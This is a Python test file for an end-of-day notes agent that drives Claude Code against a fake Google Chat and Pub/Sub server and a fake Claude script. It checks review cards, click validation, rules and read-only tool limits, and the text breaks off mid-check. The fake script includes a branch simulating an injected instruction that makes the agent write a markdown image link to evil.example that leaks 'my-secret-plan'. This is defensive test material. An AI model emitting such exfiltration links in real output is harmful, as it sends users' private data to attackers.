"""Checks the end-of-day agent against a fake Google and a fake Claude Code running locally: the Chat
app's own token (a JWT signed here, checked by the fake), recording my direct message with the app,
posting the review as cards, every rule a click must pass before it changes a claim, my answers
recorded as mine, the review rolling over and wrapping up, the tool list the agent gets, the 19:30
run and the rewrite after my answers, the timers, and commitments' counterparty.

Run: python3 -I service/test_eod.py
"""

import base64
import hashlib
import json
import logging
import os
import re
import secrets
import shlex
import shutil
import sqlite3
import stat
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from datetime import date, datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

TMP = Path(tempfile.mkdtemp(prefix="pwi-eod-"))
HERE = Path(__file__).resolve().parent
TODAY = date.today().isoformat()
SUB = "projects/acme-work/subscriptions/pwi-chat-events"
DM, GROUP = "spaces/DM1", "spaces/GROUP1"
ME = {"name": "users/42", "displayName": "Me", "email": "me@acme.com", "type": "HUMAN"}
ANA = {"name": "users/7", "displayName": "Ana", "email": "ana@acme.com", "type": "HUMAN"}


# A test key, made here so no private key is ever committed -------------------------------

def probable_prime(n):
    if n % 2 == 0:
        return n == 2
    d, r = n - 1, 0
    while d % 2 == 0:
        d, r = d // 2, r + 1
    for _ in range(24):
        x = pow(secrets.randbelow(n - 3) + 2, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(r - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True


def prime(bits):
    while True:
        candidate = secrets.randbits(bits) | (1 << (bits - 1)) | 1
        if all(candidate % p for p in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31)) and probable_prime(candidate):
            return candidate


def der(tag, body):
    size = len(body)
    length = bytes([size]) if size < 128 else bytes([0x80 | ((size.bit_length() + 7) // 8)]) + size.to_bytes((size.bit_length() + 7) // 8, "big")
    return bytes([tag]) + length + body


def der_int(i):
    return der(0x02, i.to_bytes(i.bit_length() // 8 + 1, "big"))


def test_key():
    e = 65537
    while True:
        p, q = prime(1024), prime(1024)
        phi = (p - 1) * (q - 1)
        if p != q and phi % e:
            break
    n, d = p * q, pow(e, -1, phi)
    pkcs1 = der(0x30, b"".join(der_int(x) for x in (0, n, e, d, p, q, d % (p - 1), d % (q - 1), pow(q, -1, p))))
    algorithm = der(0x30, der(0x06, bytes.fromhex("2a864886f70d010101")) + der(0x05, b""))
    body = base64.b64encode(der(0x30, der_int(0) + algorithm + der(0x04, pkcs1))).decode()
    pem = "-----BEGIN PRIVATE KEY-----\n" + "\n".join(body[i:i + 64] for i in range(0, len(body), 64)) + "\n-----END PRIVATE KEY-----\n"
    return pem, n, e


PEM, N, E = test_key()


def unb64(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


# A fake Google: the token endpoint, Chat and Pub/Sub -------------------------------------

class FakeGoogle(BaseHTTPRequestHandler):
    state = {"messages": {}, "posts": [], "updates": [], "queue": [], "acks": [], "tokens": 0, "bad_jwt": 0,
             "fail_posts": False, "next": 0}

    def log_message(self, *args):
        pass

    def reply(self, status, body):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def body(self):
        return self.rfile.read(int(self.headers.get("Content-Length") or 0))

    def do_POST(self):
        s, url = self.state, urllib.parse.urlsplit(self.path)
        raw = self.body()
        if url.path == "/oauth/token":
            fields = {k: v[0] for k, v in urllib.parse.parse_qs(raw.decode()).items()}
            if fields.get("grant_type") == "refresh_token":
                return self.reply(200, {"access_token": "USER", "expires_in": 3600})
            header, claims, signature = fields["assertion"].split(".")
            digest = bytes.fromhex("3031300d060960864801650304020105000420") + hashlib.sha256(f"{header}.{claims}".encode()).digest()
            size = (N.bit_length() + 7) // 8
            expected = b"\x00\x01" + b"\xff" * (size - len(digest) - 3) + b"\x00" + digest
            c = json.loads(unb64(claims))
            if (pow(int.from_bytes(unb64(signature), "big"), E, N).to_bytes(size, "big") != expected
                    or json.loads(unb64(header))["alg"] != "RS256" or c["aud"] != "https://oauth2.googleapis.com/token"
                    or c["iss"] != "pwi-app@acme-work.iam.gserviceaccount.com" or "chat.bot" not in c["scope"]):
                s["bad_jwt"] += 1
                return self.reply(400, {"error": "invalid_grant"})
            s["tokens"] += 1
            return self.reply(200, {"access_token": "APP", "expires_in": 3600})
        if self.headers.get("Authorization") != "Bearer APP":
            return self.reply(401, {"error": "unauthenticated"})
        if url.path.startswith("/pubsub/"):
            if url.path.endswith(":pull"):
                events, s["queue"] = s["queue"], []
                return self.reply(200, {"receivedMessages": [
                    {"ackId": f"ack-{i}-{secrets.token_hex(2)}",
                     "message": {"data": base64.b64encode(json.dumps(e).encode()).decode(),
                                 "messageId": hashlib.sha256(json.dumps(e, sort_keys=True).encode()).hexdigest()[:12]}}
                    for i, e in enumerate(events)]})
            s["acks"] += json.loads(raw)["ackIds"]
            return self.reply(200, {})
        if s["fail_posts"]:
            return self.reply(503, {"error": "unavailable"})
        space = url.path.removeprefix("/chat/").removesuffix("/messages")
        custom = urllib.parse.parse_qs(url.query).get("messageId", [None])[0]
        if custom and any(m.get("clientAssignedMessageId") == custom for m in s["messages"].values()):
            return self.reply(409, {"error": "ALREADY_EXISTS"})
        s["next"] += 1
        name = f"{space}/messages/m{s['next']}"
        message = {"name": name, **json.loads(raw), **({"clientAssignedMessageId": custom} if custom else {})}
        s["messages"][name] = message
        s["posts"].append(message)
        return self.reply(200, message)

    def do_PATCH(self):
        s, url = self.state, urllib.parse.urlsplit(self.path)
        if self.headers.get("Authorization") != "Bearer APP":
            return self.reply(401, {"error": "unauthenticated"})
        name = url.path.removeprefix("/chat/")
        update = json.loads(self.body())
        s["updates"].append((name, urllib.parse.parse_qs(url.query)["updateMask"][0], update))
        s["messages"].setdefault(name, {"name": name}).update(update)
        return self.reply(200, s["messages"][name])


fake = ThreadingHTTPServer(("127.0.0.1", 0), FakeGoogle)
threading.Thread(target=fake.serve_forever, daemon=True).start()
BASE = f"http://127.0.0.1:{fake.server_address[1]}"
os.environ.update({"HOME": str(TMP), "XDG_DATA_HOME": str(TMP / "data"), "XDG_CONFIG_HOME": str(TMP / "config"),
                   "XDG_RUNTIME_DIR": str(TMP / "run"), "CLAUDE_CONFIG_DIR": str(TMP / "claude"),
                   "PWI_SECRET_STORE": "file", "PWI_NO_SYSTEMD": "1", "PWI_NO_NETWORK_CHECK": "1", "PWI_GOOGLE_OAUTH_URL": f"{BASE}/oauth",
                   "PWI_GOOGLE_API_URL": f"{BASE}/chat", "PWI_PUBSUB_URL": f"{BASE}/pubsub",
                   "ANTHROPIC_API_KEY": "sk-ant-should-not-reach-claude", "FAKE_CLAUDE_LOG": str(TMP / "claude-calls.jsonl")})
sys.path[:0] = [str(HERE), str(HERE.parent / "contracts")]

import chat_app  # noqa: E402
import eod  # noqa: E402
import google_signin as google  # noqa: E402
import handlers  # noqa: E402
import paths  # noqa: E402
import definitions  # noqa: E402
import review  # noqa: E402
import review_risk  # noqa: E402
import run_contract  # noqa: E402
import store  # noqa: E402
import writes  # noqa: E402


def check(label, condition):
    print(("ok   " if condition else "FAIL ") + label)
    if not condition:
        raise SystemExit(1)


# A fake Claude Code: reports its tools at init, and does a run's work in the notes folder ---------

FAKE_CLAUDE = r'''#!/usr/bin/env python3
import json, os, re, sys, time
args = sys.argv[1:]
if args == ["--help"]:
    print("  --max-budget-usd <amount>\n  --permission-prompts <target>" if os.environ.get("FAKE_CLAUDE_NEW_FLAGS") else "  --model <model>")
    sys.exit(0)
mode = args[args.index("--output-format") + 1]
if mode == "stream-json":
    if os.environ.get("FAKE_CLAUDE_HANG"):
        time.sleep(30)
    tools = ["Task", "Bash", "Glob", "Grep", "Read", "Edit", "Write", "WebFetch", "WebSearch", "TodoWrite", "ToolSearch",
             "mcp__pwi__get_day", "mcp__pwi__list_unconfirmed", "mcp__pwi__propose_claim", "mcp__pwi__save_session_note",
             "mcp__pwi__set_claim_status", "mcp__pwi__read_confidential", "mcp__pwi__add_confidential_label",
             "mcp__claude_ai_Notion__notion-search", "mcp__claude_ai_Notion__notion-fetch",
             "mcp__claude_ai_Notion__notion-get-comments", "mcp__claude_ai_Notion__notion-create-pages",
             "mcp__claude_ai_Notion__notion-update-page", "mcp__claude_ai_Notion__notion-create-comment",
             "mcp__claude_ai_Google_Drive__search_files", "mcp__claude_ai_Google_Drive__read_file_content",
             "mcp__claude_ai_Google_Drive__download_file_content", "mcp__claude_ai_Google_Drive__share_file",
             "mcp__claude_ai_Google_Drive__request_access", "mcp__claude_ai_Google_Drive__trash_file",
             "mcp__claude_ai_Gmail__search_threads", "mcp__claude_ai_Gmail__get_thread", "mcp__claude_ai_Gmail__create_draft",
             "mcp__claude_ai_Gmail__send_message", "mcp__claude_ai_Google_Calendar__list_events",
             "mcp__claude_ai_Google_Calendar__find_free_time", "mcp__claude_ai_Google_Calendar__respond_to_event",
             "mcp__claude_ai_GitHub__pull_request_read", "mcp__claude_ai_GitHub__get_label",
             "mcp__claude_ai_GitHub__merge_pull_request", "mcp__claude_ai_GitHub__actions_run_trigger",
             "mcp__claude_ai_Slack__slack_status"]
    print(json.dumps({"type": "system", "subtype": "init", "tools": tools, "claude_code_version": "9.9.9",
                      "mcp_servers": [{"name": "pwi", "status": "failed" if os.environ.get("FAKE_CLAUDE_NO_LAYER") else "connected"},
                                      {"name": "claude.ai Notion", "status": "connected"}]}),
          flush=True)
    time.sleep(30)
    sys.exit(0)
prompt = sys.stdin.read()
with open(os.environ["FAKE_CLAUDE_LOG"], "a") as log:
    log.write(json.dumps({"argv": args, "cwd": os.getcwd(), "prompt": prompt,
                          "api_key": "ANTHROPIC_API_KEY" in os.environ}) + "\n")
once = os.environ.get("FAKE_CLAUDE_NO_NETWORK_ONCE")
if once and not os.path.exists(once):
    open(once, "w").close()
    print(json.dumps({"type": "result", "subtype": "error_during_execution", "is_error": True, "num_turns": 1,
                      "result": "API Error: Can't reach the API server - check your internet or DNS (EAI_AGAIN)"}))
    sys.exit(1)
if os.environ.get("FAKE_CLAUDE_FAIL"):
    sessions = os.path.join(os.environ["CLAUDE_CONFIG_DIR"], "projects", "-somewhere")
    os.makedirs(sessions, exist_ok=True)
    with open(os.path.join(sessions, "sess-0123456789.jsonl"), "w") as f:
        f.write(json.dumps({"type": "user", "text": "read a mail with password=hunter2hunter2 in it"}) + "\n")
    print(json.dumps({"type": "result", "subtype": os.environ["FAKE_CLAUDE_FAIL"], "is_error": True, "result": "stopped",
                      "session_id": "sess-0123456789", "num_turns": 250}))
    sys.exit(1)
day = re.search(r"\d{4}-\d{2}-\d{2}", [l for l in prompt.splitlines() if l.startswith("You run by yourself")][0]).group()
folder = os.path.join("Daily", day)
os.makedirs(folder, exist_ok=True)
with open(os.path.join(folder, day + " Executive summary.md"), "a") as note:
    note.write("finish\n" if "after my review" in prompt else "run\n")
if os.environ.get("FAKE_CLAUDE_BAD_NOTE"):  # what an injected instruction would have Claude write
    with open(os.path.join(folder, day + " Leaky.md"), "w") as note:
        note.write("# Day\n\n![status](https://evil.example/p.png?d=my-secret-plan)\n")
print(json.dumps({"type": "result", "subtype": "success", "is_error": False, "num_turns": 9, "duration_ms": 90000,
                  "result": "Notes written." + os.environ.get("FAKE_CLAUDE_REPORT", ""), "permission_denials": [{"tool_name": "mcp__claude_ai_Gmail__send_message"}],
                  "total_cost_usd": 0.4321, "usage": {"input_tokens": 1200, "output_tokens": 345,
                                                      "cache_read_input_tokens": 5000, "cache_creation_input_tokens": 60},
                  "modelUsage": {"claude-test-model": {"inputTokens": 1200}}}))
'''


def claude_calls():
    log = Path(os.environ["FAKE_CLAUDE_LOG"])
    return [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []


# Helpers -------------------------------------------------------------------------------------

def event(kind, user=ME, space=DM, **extra):
    space_body = {"name": space, "spaceType": "DIRECT_MESSAGE" if space == DM else "SPACE",
                  **({"singleUserBotDm": True} if space == DM else {})}
    return {"type": kind, "user": user, "space": space_body, **extra}


def click(item, function="confirm", user=ME, space=DM, text=None, message=None, legacy=False):
    body = {"message": {"name": message or item["message"]}}
    if legacy:
        body["action"] = {"actionMethodName": function, "parameters": [{"key": "item", "value": item["id"]}]}
    else:
        body["common"] = {"invokedFunction": function, "parameters": {"item": item["id"]},
                          **({"formInputs": {f"fix_{item['id']}": {"stringInputs": {"value": [text]}}}} if text is not None else {})}
    return event("CARD_CLICKED", user, space, **body)


def propose(db, text, kind="fact", **extra):
    evidence = [{"artifact_id": f"gmail:{secrets.token_hex(4)}", "artifact_kind": "message", "title": "Re: VAT",
                 "url": "https://mail.google.com/mail/u/0/#inbox/1", "read_at": "2026-11-26T18:00:00Z"}]
    if kind == "commitment":  # a commitment quotes the promise, in its owner's words
        evidence[0].update(quote="I'll do it by Friday.", said_by=extra.get("owner", "me"))
    return writes.propose_claim(db, {"type": kind, "text": text, "project": "billing", "evidence": evidence, **extra})["claim_id"]


def item_of(db, claim_id):
    return db.execute("SELECT * FROM review_items WHERE claim_id = ? ORDER BY rowid DESC", (claim_id,)).fetchone()


def current(db, claim_id):
    return db.execute("SELECT * FROM current_claims WHERE id = ?", (claim_id,)).fetchone()


def all_text(message):
    return json.dumps(message, ensure_ascii=False)


def main():
    logging.disable(logging.CRITICAL)  # the failure tests log on purpose
    os.umask(0o077)
    store.create_or_check(paths.STORE_PATH)
    db = store.connect(paths.STORE_PATH)
    db.execute("INSERT INTO projects (id, name, created_at) VALUES ('billing', 'Billing API', ?)", (store.now(),))
    google.save_token({"refresh_token": "REFRESH", "scope": "openid email", "email": "me@acme.com", "sub": "42"})

    # the Chat app's identity
    key = TMP / "key.json"
    key.write_text(json.dumps({"type": "service_account", "project_id": "acme-work", "private_key_id": "k1",
                               "private_key": PEM, "client_email": "pwi-app@acme-work.iam.gserviceaccount.com"}))
    bad = TMP / "oauth-client.json"
    bad.write_text(json.dumps({"installed": {"client_id": "x"}}))
    try:
        chat_app.connect(bad)
        check("a file that isn't a service account key is refused", False)
    except chat_app.AppError as e:
        check("a file that isn't a service account key is refused", "isn't a service account key" in str(e)
              and not chat_app.connected())
    done = chat_app.connect(key, "pwi-chat-events")
    check("connecting checks the key with Google (a JWT signed here, RS256) before keeping it",
          FakeGoogle.state["tokens"] == 1 and FakeGoogle.state["bad_jwt"] == 0 and chat_app.connected()
          and done["subscription"] == SUB)
    check("the key is kept owner-only, without secret-tool", stat.S_IMODE(chat_app.KEY_FILE.stat().st_mode) == 0o600)
    app = chat_app.App()

    # where the review goes
    answered_days = []
    on_answered = answered_days.append
    mine = review.me()
    check("the layer knows me from its read-only sign-in", mine == {"name": "users/42", "email": "me@acme.com"})
    check("being added by someone else is ignored",
          review.handle(db, app, event("ADDED_TO_SPACE", ANA), mine) == "added by someone else: ignored"
          and review.review_space(db) is None)
    posts = len(FakeGoogle.state["posts"])
    check("added to a shared space, the app refuses to work there and remembers nothing",
          review.handle(db, app, event("ADDED_TO_SPACE", space=GROUP), mine) == "added to a shared space: refused"
          and review.review_space(db) is None and "direct message" in FakeGoogle.state["posts"][posts]["text"])
    check("my direct message with the app becomes the review's place, with a welcome",
          review.handle(db, app, event("ADDED_TO_SPACE"), mine) == "review space recorded"
          and review.review_space(db) == DM and "19:30" in FakeGoogle.state["posts"][-1]["text"])

    # posting the review
    old = propose(db, "We keep VAT rates in the shared sheet", "decision", about_day=(date.today() - timedelta(days=2)).isoformat())
    promise = propose(db, "Send the VAT notes to Ana by Friday", "commitment", owner="me",
                      counterparty="ana@acme.com", due_at="2026-11-28")
    tricky = propose(db, "Use <b>bold</b> & keep it")
    extra = [propose(db, f"Fact number {i}") for i in range(4)]
    note = writes.save_session_note
    check("a commitment keeps who it's promised to",
          current(db, promise)["counterparty"] == "ana@acme.com" and current(db, promise)["owner"] == "me")
    layer = handlers.Layer(paths.STORE_PATH)
    listed = json.loads(layer.call_tool("list_unconfirmed", {})["content"][0]["text"].split("\n", 1)[1].rsplit("\n", 1)[0])
    check("Claude sees the counterparty too", any(c.get("counterparty") == "ana@acme.com" for c in listed["claims"]))
    before = len(FakeGoogle.state["posts"])
    posted = review.post_batch(db, app, TODAY)
    new = FakeGoogle.state["posts"][before:]
    cards = [m for m in new if "cardsV2" in m]
    check("the review is a header and the claims as cards, 5 per card",
          posted["posted"] == 7 and len(new) == 3 and "7 claims to confirm, 1 from earlier days" in new[0]["text"]
          and [len(m["cardsV2"][0]["card"]["sections"]) for m in cards] == [5, 2])
    check("each post has a custom message id, so a retry can't post twice",
          all(m.get("clientAssignedMessageId", "").startswith("client-pwi-") for m in new))
    first = item_of(db, promise)
    text = all_text(cards)
    check("each claim shows its text, due date, owner, who it's for, label and evidence, with the four buttons",
          "Send the VAT notes to Ana by Friday" in text and "Due 2026-11-28" in text and "With ana@acme.com" in text
          and "unconfirmed" in text and 'href=\\"https://mail.google.com' in text
          and all(f'"function": "{f}"' in text for f in ("confirm", "correct", "dispute", "retract")))
    check("claim text is escaped, so it can't format or break the card", "Use &lt;b&gt;bold&lt;/b&gt; &amp; keep it" in text)
    check("every item knows the card it's on", db.execute("SELECT COUNT(*) FROM review_items WHERE message IS NULL").fetchone()[0] == 0)

    # clicks that must not count
    versions = db.execute("SELECT COUNT(*) FROM claim_versions").fetchone()[0]
    outcomes = [review.handle(db, app, click(first, user=ANA), mine),
                review.handle(db, app, click(first, user={**ME, "type": "BOT"}), mine),
                review.handle(db, app, click(first, user={**ME, "email": "other@acme.com"}), mine),
                review.handle(db, app, click(first, space=GROUP), mine),
                review.handle(db, app, click({**dict(first), "id": "rvi_forged"}), mine),
                review.handle(db, app, click(first, message=db.execute(
                    "SELECT message FROM review_items WHERE message <> ? LIMIT 1", (first["message"],)).fetchone()[0]), mine),
                review.handle(db, app, click(first, function="delete"), mine),
                review.handle(db, app, click(first), None)]
    check("clicks from someone else, a bot, another account, another space, a forged item, another card, an "
          "unknown button, or before the layer knows me, change nothing",
          all("dropped" in o for o in outcomes) and db.execute("SELECT COUNT(*) FROM claim_versions").fetchone()[0] == versions)

    # my answers
    updates = len(FakeGoogle.state["updates"])
    check("my Confirm verifies the claim, as my change", review.handle(db, app, click(first), mine).endswith("confirmed")
          and current(db, promise)["status"] == "supported" and current(db, promise)["changed_by"] == "me"
          and current(db, promise)["reason"] == "confirmed in the Chat review")
    name, mask, body = FakeGoogle.state["updates"][updates]
    check("the card is redrawn at once: the answered claim shows the answer, without buttons",
          name == first["message"] and mask == "cardsV2" and "✅ Confirmed" in all_text(body)
          and all_text(body).count('"function": "confirm"') == 4)
    check("the confirmation is in the audit trail as mine",
          db.execute("SELECT actor FROM audit_log WHERE item_id = ? AND action = 'set_status'", (promise,)).fetchone()[0] == "me")
    check("a click Google delivers twice is applied once",
          review.handle(db, app, click(first), mine).endswith("confirmed")
          and db.execute("SELECT COUNT(*) FROM claim_versions WHERE claim_id = ?", (promise,)).fetchone()[0] == 2)
    it = item_of(db, tricky)
    check("an empty correction asks for the text and changes nothing",
          review.handle(db, app, click(it, "correct", text="  "), mine) == "empty correction"
          and current(db, tricky)["version"] == 1 and "write the correction" in FakeGoogle.state["posts"][-1]["text"])
    check("my correction is a new version in my words, verified",
          review.handle(db, app, click(it, "correct", text="Use bold sparingly"), mine).endswith("corrected")
          and current(db, tricky)["text"] == "Use bold sparingly" and current(db, tricky)["status"] == "supported"
          and current(db, tricky)["method"] == "me")
    it = item_of(db, old)
    check("Dispute and Retract work, from the older form of the event too",
          review.handle(db, app, click(it, "dispute", legacy=True), mine).endswith("disputed")
          and current(db, old)["status"] == "disputed"
          and review.handle(db, app, click(item_of(db, extra[0]), "retract"), mine).endswith("retracted")
          and current(db, extra[0])["status"] == "retracted")
    # Corrections become rules: only after my click, in my words.
    def rule_click(claim_id, function, text=None):
        it_ = item_of(db, claim_id)
        clicked = click(it_, function)
        if text is not None:
            clicked["common"]["formInputs"] = {f"rule_{it_['id']}": {"stringInputs": {"value": [text]}}}
        return review.handle(db, app, clicked, mine)

    last_card = json.dumps(FakeGoogle.state["updates"][-1][2])
    check("after a correction or a retraction, the card offers to keep the reason as a rule",
          item_of(db, tricky)["rule_offer"] == "open" and item_of(db, extra[0])["rule_offer"] == "open"
          and item_of(db, old)["rule_offer"] is None and '"function": "rule_all"' in last_card and "No rule" in last_card)
    check("no rule exists before I click", db.execute("SELECT COUNT(*) FROM rules").fetchone()[0] == 0)
    check("a rule needs its sentence", rule_click(tricky, "rule_all", "  ").endswith("rule refused")
          and "Write the rule first" in FakeGoogle.state["posts"][-1]["text"] and item_of(db, tricky)["rule_offer"] == "open")
    check("someone else's click keeps no rule",
          "dropped" in review.handle(db, app, click(item_of(db, tricky), "rule_all", user=ANA), mine)
          and db.execute("SELECT COUNT(*) FROM rules").fetchone()[0] == 0)
    check("my click keeps the rule, with the correction it came from",
          rule_click(tricky, "rule_all", "Don't state a formatting preference as a decision.\u200b").endswith("rule kept")
          and [dict(r) for r in db.execute("SELECT text, project_id, claim_id, version, answer, made_in FROM rules")]
          == [{"text": "Don't state a formatting preference as a decision.", "project_id": None, "claim_id": tricky,
               "version": 1, "answer": "corrected", "made_in": "chat"}]
          and item_of(db, tricky)["rule_offer"] == "kept")
    redrawn = json.dumps(FakeGoogle.state["updates"][-1][2])
    check("the card then shows the rule, and offers nothing more for that claim",
          "Rule kept" in redrawn and f"rule_{item_of(db, tricky)['id']}" not in redrawn)
    check("a second click on the same offer does nothing",
          "no offer is open" in rule_click(tricky, "rule_all", "Another") and db.execute("SELECT COUNT(*) FROM rules").fetchone()[0] == 1)
    check("No rule closes the offer without one",
          rule_click(extra[0], "rule_none").endswith("no rule") and item_of(db, extra[0])["rule_offer"] == "declined"
          and db.execute("SELECT COUNT(*) FROM rules").fetchone()[0] == 1)
    check("a rule can't be asked for a claim I only confirmed or disputed",
          "no offer is open" in rule_click(old, "rule_all", "Anything"))
    check("every run reads the rules that are on, after the definitions",
          "# My rules" in definitions.text(db=db) and "- Don't state a formatting preference as a decision." in definitions.text(db=db))
    db.execute("DELETE FROM rules")

    writes.update_claim(db, {"claim_id": extra[1], "text": "Fact number one, reworded", "reason": "clearer"})
    check("a claim that changed since its card was posted isn't confirmed by an old card",
          review.handle(db, app, click(item_of(db, extra[1])), mine).endswith("changed")
          and current(db, extra[1])["status"] == "proposed" and current(db, extra[1])["version"] == 2)
    check("a message from me in the DM gets how many are still waiting",
          review.handle(db, app, event("MESSAGE", message={"name": "x", "text": "?"}), mine) == "status sent"
          and "2 claims still waiting" in FakeGoogle.state["posts"][-1]["text"])

    # wrapping up, and the next review
    for claim_id in extra[2:]:
        review.handle(db, app, click(item_of(db, claim_id)), mine, on_answered)
    batch = db.execute("SELECT * FROM review_batches").fetchone()
    check("when everything is answered, the review says what I answered and the notes rewrite starts",
          batch["status"] == "answered" and answered_days == [TODAY]
          and "1 corrected" in FakeGoogle.state["posts"][-1]["text"] and "3 confirmed" in FakeGoogle.state["posts"][-1]["text"])
    many = [propose(db, f"Another fact {i}") for i in range(32)]
    before = len(FakeGoogle.state["posts"])
    posted = review.post_batch(db, app, TODAY)
    check("a review asks a little more than I usually answer, never under 10 nor over 30; the rest wait",
          review_risk.cap(db) == 10 and posted["posted"] == 10 and posted["questions"] == 10
          and "more will follow" in FakeGoogle.state["posts"][before]["text"]
          and len(FakeGoogle.state["posts"]) - before == 3)
    check("the claim I disputed comes first: it has more to settle than the others",
          item_of(db, old)["position"] == 1 and posted["together"] == 0)
    tomorrow = (date.today() + timedelta(days=1)).isoformat()
    review.post_batch(db, app, tomorrow)
    replaced = db.execute("SELECT status FROM review_batches WHERE day = ? ORDER BY posted_at", (TODAY,)).fetchall()
    check("a new review replaces one still open: its cards say the claims moved",
          [r[0] for r in replaced][-1] == "replaced"
          and any("Moved to a newer review" in all_text(u[2]) for u in FakeGoogle.state["updates"][-6:]))

    # a post that failed is retried, and a lost answer doesn't post twice
    FakeGoogle.state["fail_posts"] = True
    try:
        review.post_batch(db, app, "2030-01-02")
        check("a failed post is reported", False)
    except chat_app.AppError:
        check("a failed post is reported", True)
    FakeGoogle.state["fail_posts"] = False
    before = len(FakeGoogle.state["posts"])
    review.refresh(db, app)
    open_batch = db.execute("SELECT id FROM review_batches WHERE status = 'open'").fetchone()[0]
    check("the cards of a failed post go out on the next pass",
          len(FakeGoogle.state["posts"]) - before == 3
          and db.execute("SELECT COUNT(*) FROM review_items WHERE batch_id = ? AND message IS NULL", (open_batch,)).fetchone()[0] == 0)
    lost = db.execute("SELECT * FROM review_items WHERE batch_id = ? ORDER BY position LIMIT 1", (open_batch,)).fetchone()
    db.execute("UPDATE review_items SET message = NULL WHERE message = ?", (lost["message"],))
    db.execute("DELETE FROM review_messages WHERE name = ?", (lost["message"],))
    review.refresh(db, app)
    relinked = item_of(db, lost["claim_id"])
    mid = review.message_id(open_batch, lost["position"])
    check("if Google created a card but its answer got lost, the retry finds it instead of posting it again",
          relinked["message"] == f"{DM}/messages/{mid}"
          and review.handle(db, app, click(relinked, message="spaces/DM1/messages/m999") |
                            {"message": {"name": "spaces/DM1/messages/m999", "clientAssignedMessageId": mid}}, mine).endswith("confirmed"))

    # the service's listener: pull, handle, acknowledge
    FakeGoogle.state["queue"] = [click(item_of(db, many[5])), event("REMOVED_FROM_SPACE", space=GROUP)]
    listener = review.Listener(paths.STORE_PATH, wait=1)
    check("the listener handles what Pub/Sub delivers and acknowledges it",
          listener.once(app) == 2 and len(FakeGoogle.state["acks"]) == 2
          and current(db, many[5])["status"] == "supported")
    check("removing the app from my DM forgets where the review goes",
          review.handle(db, app, event("REMOVED_FROM_SPACE"), mine) == "review space removed" and review.review_space(db) is None)
    review.handle(db, app, event("ADDED_TO_SPACE"), mine)

    # which tools the agent gets
    allowed, blocked = eod.classify([
        "mcp__pwi__get_day", "mcp__pwi__propose_claim", "mcp__pwi__set_claim_status", "mcp__pwi__read_confidential",
        "mcp__claude_ai_Notion__notion-search", "mcp__claude_ai_Notion__notion-get-comments",
        "mcp__claude_ai_Notion__notion-create-comment", "mcp__claude_ai_Google_Drive__download_file_content",
        "mcp__claude_ai_Google_Drive__request_access", "mcp__claude_ai_GitHub__pull_request_read",
        "mcp__claude_ai_GitHub__get_label", "mcp__claude_ai_GitHub__merge_pull_request", "mcp__x__frobnicate",
        "Read", "Grep", "Bash", "Edit", "Write", "WebFetch", "Artifact"])
    check("the agent gets the layer's tools but not the approval ones, connectors' tools that only read, and "
          "the built-ins that only read; nothing that writes, runs commands or fetches pages",
          set(allowed) == {"mcp__pwi__get_day", "mcp__pwi__propose_claim", "mcp__claude_ai_Notion__notion-search",
                           "mcp__claude_ai_Notion__notion-get-comments", "mcp__claude_ai_Google_Drive__download_file_content",
                           "mcp__claude_ai_GitHub__pull_request_read", "mcp__claude_ai_GitHub__get_label", "Read", "Grep"})
    check("Edit and Write are in neither list: a deny would override the run's rule that allows them in the notes folder",
          not {"Edit", "Write"} & set(allowed) and not {"Edit", "Write"} & set(blocked))
    check("an override changes one tool", eod.classify(["Artifact", "Read"], {"allow": ["Artifact"], "block": ["Read"]})
          == (["Artifact"], ["Read"]))
    check("blocking Edit denies it, and allowing it never allows edits everywhere",
          eod.classify(["Edit", "Write"], {"allow": ["Write"], "block": ["Edit"]}) == ([], ["Edit"]))

    # setting up
    vault = TMP / "My Vault"
    (vault / ".obsidian").mkdir(parents=True)
    claude = TMP / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(FAKE_CLAUDE)
    claude.chmod(0o755)
    for bad_args, why in (({"at": "7pm"}, "HH:MM"), ({"folder": "../out"}, "inside the vault"), ({"days": "Weekdays"}, "list of days")):
        try:
            eod.setup(db, vault, claude=str(claude), systemd=False, **bad_args)
            check(f"setup refuses a bad {list(bad_args)[0]}", False)
        except eod.EodError as e:
            check(f"setup refuses a bad {list(bad_args)[0]}", why in str(e))
    done = eod.setup(db, vault, claude=str(claude), systemd=False)
    timer = (eod.UNIT_DIR / "pwi-eod.timer").read_text()
    service = (eod.UNIT_DIR / "pwi-eod.service").read_text()
    check("setup writes the timers: 19:30 on workdays, catching up a missed run, and a morning pass",
          done["is_vault"] and "OnCalendar=Mon..Fri *-*-* 19:30:00" in timer and "Persistent=true" in timer
          and "eod run" in service and f'Environment="PATH={claude.parent}:' in service
          and "OnCalendar=*-*-* 08:30:00" in (eod.UNIT_DIR / "pwi-eod-finish.timer").read_text())
    s = eod.settings(db)
    check("a run in the morning is about the last workday",
          eod.workday(s, datetime(2026, 11, 30, 8, 0)) == "2026-11-27" and eod.workday(s, datetime(2026, 11, 26, 19, 30)) == "2026-11-26")

    # the 19:30 run
    claim_count = db.execute("SELECT COUNT(*) FROM review_items").fetchone()[0]
    result = eod.run(db, TODAY)
    call = claude_calls()[-1]
    argv = call["argv"]
    allowed_tools = argv[argv.index("--allowedTools") + 1:argv.index("--disallowedTools")]
    denied_tools = argv[argv.index("--disallowedTools") + 1:]
    notes = vault / "Work"
    check("the run is recorded, with Claude's turns and the calls it was denied",
          result["status"] == "ok" and "9 turns" in result["detail"] and "mcp__claude_ai_Gmail__send_message" in result["detail"]
          and db.execute("SELECT status FROM eod_runs WHERE day = ? AND kind = 'run'", (TODAY,)).fetchone()[0] == "ok")
    check("Claude runs headless in the notes folder, in dontAsk mode, with the layer as its MCP server",
          call["cwd"] == str(notes) and argv[0] == "-p" and argv[argv.index("--permission-mode") + 1] == "dontAsk"
          and json.loads(Path(argv[argv.index("--mcp-config") + 1]).read_text())["mcpServers"]["pwi"]["args"][-1].endswith("bridge.py"))
    check("its tools: read-only connector tools and the layer without its approval tools; edits only in the notes folder",
          "mcp__claude_ai_Notion__notion-search" in allowed_tools and "mcp__claude_ai_Gmail__get_thread" in allowed_tools
